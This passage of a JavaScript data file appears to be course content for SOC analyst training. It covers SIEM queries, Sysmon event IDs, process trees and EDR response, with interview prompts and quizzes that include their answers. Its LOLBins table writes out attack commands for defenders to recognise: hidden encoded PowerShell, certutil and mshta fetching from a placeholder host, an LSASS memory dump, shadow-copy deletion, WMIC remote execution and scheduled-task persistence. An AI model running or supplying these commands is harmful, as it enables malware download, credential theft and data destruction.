          ['Security Onion', 'Free distro bundling Suricata, Zeek and Elastic for network monitoring labs.', 'so-status']
        ] },
        { type: 'note', text: 'Wazuh rule levels run from 0 to 15. Level 12+ is usually treated as high severity. Rules have IDs and groups (for example the group `authentication_failed`), and you filter on fields like `agent.name`, `data.srcip` or `data.win.system.eventID`.' },
        { type: 'exam', title: 'Interview hooks', items: ['"What is the difference between a SIEM and EDR?" SIEM = logs from everything, central correlation. EDR = deep visibility and response on endpoints.', '"How do you reduce false positives?" Tune: exclusions for known-good, better thresholds, correlation with a second signal, asset context.', 'Write one SPL and one KQL query from memory: failed logins per IP over a threshold.'] }
      ],
      quiz: [
        { q: 'What does "normalisation" in a SIEM mean?', o: ['Deleting old logs', 'Mapping different log formats to common field names', 'Encrypting logs', 'Sending alerts by SMS'], a: 1, why: 'So src_ip means the same thing for a firewall and a web server.' },
        { q: 'In SPL, which command counts events per source IP?', o: ['| table src_ip', '| stats count by src_ip', '| sort src_ip', '| head 10'], a: 1, why: 'stats count by <field> is the workhorse.' },
        { q: 'Which query language does Microsoft Sentinel use?', o: ['SPL', 'SQL', 'KQL', 'Python'], a: 2, why: 'Kusto Query Language, also used in Defender XDR advanced hunting.' }
      ]
    },
    {
      id: 'soc-edr', title: 'EDR, Sysmon and process trees', tag: 'SOC 2.4', level: 'Intermediate', time: '16 min',
      chips: ['Sysmon IDs', 'parent-child', 'LOLBins'],
      blocks: [
        { type: 'lead', text: 'A process tree is a **family tree** of programs. Word giving birth to PowerShell is like a toaster giving birth to a drill. Possible, but you would want to know why. Most endpoint detection is spotting weird parents and weird children.' },
        { type: 'widget', name: 'proctree' },
        { type: 'table', title: 'Sysmon event IDs worth knowing', head: ['ID', 'Event', 'Use it to spot'], rows: [
          ['1', 'Process create (with command line, hashes, parent)', 'Malicious commands, odd parent-child pairs'],
          ['3', 'Network connection', 'Processes that should never talk to the internet (notepad, rundll32)'],
          ['7', 'Image (DLL) loaded', 'DLL side-loading'],
          ['8', 'CreateRemoteThread', 'Code injection into another process'],
          ['10', 'Process access', 'Tools opening LSASS to steal passwords'],
          ['11', 'File create', 'Malware dropping files, ransom notes'],
          ['12 / 13', 'Registry key created / value set', 'Run-key persistence'],
          ['22', 'DNS query', 'Which process looked up which domain'],
          ['23 / 26', 'File delete (archived / detected)', 'Wipers and cleanup']
        ] },
        { type: 'table', title: 'LOLBins: legit Windows tools attackers borrow', head: ['Command', 'Normal use', 'Abuse'], rows: [
          ['`powershell -nop -w hidden -enc <base64>`', 'Automation', 'Hidden encoded download-and-run'],
          ['`certutil -urlcache -split -f http://x/a.exe a.exe`', 'Certificates', 'Downloading malware'],
          ['`rundll32 comsvcs.dll, MiniDump <pid> l.dmp full`', 'Run DLL functions', 'Dumping LSASS memory (passwords)'],
          ['`mshta http://x/a.hta`', 'HTML apps', 'Running remote script'],
          ['`vssadmin delete shadows /all /quiet`', 'Manage backups', 'Ransomware deleting restore points'],
          ['`wmic /node:10.0.0.5 process call create "cmd /c ..."`', 'Admin tasks', 'Remote execution / lateral movement'],
          ['`schtasks /create /tn upd /tr C:\\Users\\Public\\u.exe /sc onlogon`', 'Scheduling', 'Persistence']
        ] },
        { type: 'cards', title: 'What EDR lets you do as L1', items: [
          ['🧯', 'Isolate host', 'Cut it off from everything except the EDR console.'],
          ['✂️', 'Kill process', 'Stop the malicious process.'],
          ['📦', 'Quarantine file', 'Move the file somewhere it cannot run.'],
          ['🧾', 'Collect triage package', 'Grab logs, memory, autoruns for L2.'],
          ['🔍', 'Hunt across fleet', '"Which other machines ran this hash?"']
        ] },
        { type: 'tools', items: [['Sysmon', 'Free Microsoft tool that adds rich process, network and registry logs. Start with the SwiftOnSecurity or Olaf Hartong config.', 'sysmon64.exe -accepteula -i sysmonconfig.xml'], ['Process Explorer / Process Hacker', 'See the live process tree, signatures and network on one machine.', 'procexp64.exe'], ['Autoruns', 'Lists everything that starts automatically: great for finding persistence.', 'autorunsc -a * -h -s']] },
        { type: 'exam', title: 'Interview hooks', items: ['"Which parent-child relationships are suspicious?" Office apps → cmd/PowerShell, w3wp.exe (IIS) → cmd (web shell), svchost.exe not started by services.exe, anything running from Temp, Public or Downloads.', '"EDR vs antivirus?" AV matches known-bad files. EDR records behaviour, alerts on techniques and lets you respond (isolate, kill, hunt).'] }
      ],
      quiz: [
        { q: 'WINWORD.EXE spawns powershell.exe with -enc. Most likely?', o: ['Normal spell-check', 'A malicious macro running encoded PowerShell', 'Windows Update', 'A printer driver'], a: 1, why: 'Office spawning a shell is a classic macro-malware pattern.' },
        { q: 'Which Sysmon event shows a process opening LSASS (credential theft)?', o: ['Event 1', 'Event 3', 'Event 10', 'Event 22'], a: 2, why: 'Event 10 = ProcessAccess. Target LSASS + odd source = alert.' },
        { q: '`vssadmin delete shadows /all /quiet` on a user laptop usually means…', o: ['Disk cleanup', 'Ransomware removing restore points before encrypting', 'Antivirus update', 'Driver install'], a: 1, why: 'T1490 Inhibit System Recovery. Treat as critical.' }
      ]
    }
  ]
});
